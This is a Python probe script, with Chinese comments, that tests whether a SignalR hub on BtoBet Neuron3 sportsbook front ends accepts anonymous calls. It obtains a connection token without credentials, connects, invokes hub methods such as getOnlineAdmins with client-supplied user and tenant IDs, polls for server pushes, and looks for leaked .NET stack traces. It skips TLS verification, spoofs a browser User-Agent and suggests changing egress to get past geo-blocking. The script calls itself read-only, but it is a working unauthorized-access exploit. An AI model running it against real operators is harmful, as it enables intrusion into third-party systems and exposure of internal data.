#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
BtoBet Neuron3 体育前台 SignalR Hub 未授权调用探测（只读）
用法: python3 btobet_signalr_unauth_probe.py sports.<operator-domain> [hubName]
前提: 目标 /signalr 未做凭据/IP 限制；执行机有系统代理时本脚本已 trust_env=False。
"""
import json, sys, urllib3, requests

urllib3.disable_warnings()
HOST = sys.argv[1] if len(sys.argv) > 1 else "sports.<operator-domain>"
HUB  = sys.argv[2] if len(sys.argv) > 2 else "authorizationBetslipsHub"
BASE = f"https://{HOST}"
S = requests.Session(); S.trust_env = False; S.verify = False
UA = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120 Safari/537.36"}
CD = json.dumps([{"name": HUB}], separators=(",", ":"))

def q(url):
    return S.get(url, headers=UA, timeout=20, allow_redirects=False)

# 1) Hub 清单（匿名应可读；含 proxies['<hub>'] 与全部服务端方法名）
r = q(f"{BASE}/signalr/hubs")
print(f"[1] GET /signalr/hubs -> {r.status_code} {len(r.content)}B")
hit = [l for l in r.text.splitlines() if "proxies[" in l]
for l in hit[:10]: print("    ", l.strip()[:160])

# 2) negotiate：零凭据换发 ConnectionToken
r = S.post(f"{BASE}/signalr/negotiate",
           params={"clientProtocol": "1.5", "connectionData": CD},
           headers=UA, timeout=20, allow_redirects=False)
print(f"[2] POST /signalr/negotiate -> {r.status_code} {r.text[:160]}")
tok = r.json().get("ConnectionToken")
if not tok: sys.exit("no ConnectionToken (403/986B = CloudFront 国家封锁，换出口重试)")

p = {"transport": "longPolling", "clientProtocol": "1.5",
     "connectionToken": tok, "connectionData": CD}
# 3) connect：匿名建连
r = S.post(f"{BASE}/signalr/connect", params=p, headers=UA, timeout=20, allow_redirects=False)
print(f"[3] POST /signalr/connect -> {r.status_code} {r.text[:160]}")

# 4) send：Hub 级鉴权缺失验证（客户端自报 userID/tenantID/username）
def send(method, args, mid):
    data = {"H": HUB, "M": method, "A": args, "I": str(mid)}
    r = S.post(f"{BASE}/signalr/send", params=p,
               data={"data": json.dumps(data, separators=(",", ":"))},
               headers=UA, timeout=20, allow_redirects=False)
    print(f"[4.{mid}] send {method}{args} -> {r.status_code} {r.text[:400]}")
    return r

send("connect", ["1234", "1", "1", "probe"], 0)      # 期望 {"I":"0"} 无异常
send("getOnlineAdmins", ["1", "1"], 1)               # 期望回显完整方法签名（Potential candidates）
send("getOnlineAdmins", ["1", "1", "0"], 2)          # 期望 200 + .NET 堆栈（真执行）

# 5) poll：确认服务端把匿名连接当合法客户端并主动推送事件
r = S.get(f"{BASE}/signalr/poll", params={**p, "messageId": "100"},
          headers=UA, timeout=20, allow_redirects=False)
print(f"[5] GET /signalr/poll -> {r.status_code} {r.text[:300]}")

print("""
判据汇总:
  negotiate 200 + ConnectionToken、connect 200 {"S":1}、send 200 {"I":...} 无 401/302  => Hub 未鉴权
  错误正文含 "Potential candidates are:" 或 "at Seavus.F1.SB.Web.Hubs." => 内部类型/签名泄露
只读边界: connect / getOnlineAdmins / poll；不要调用任何带写入或授权状态变更语义的方法。
""")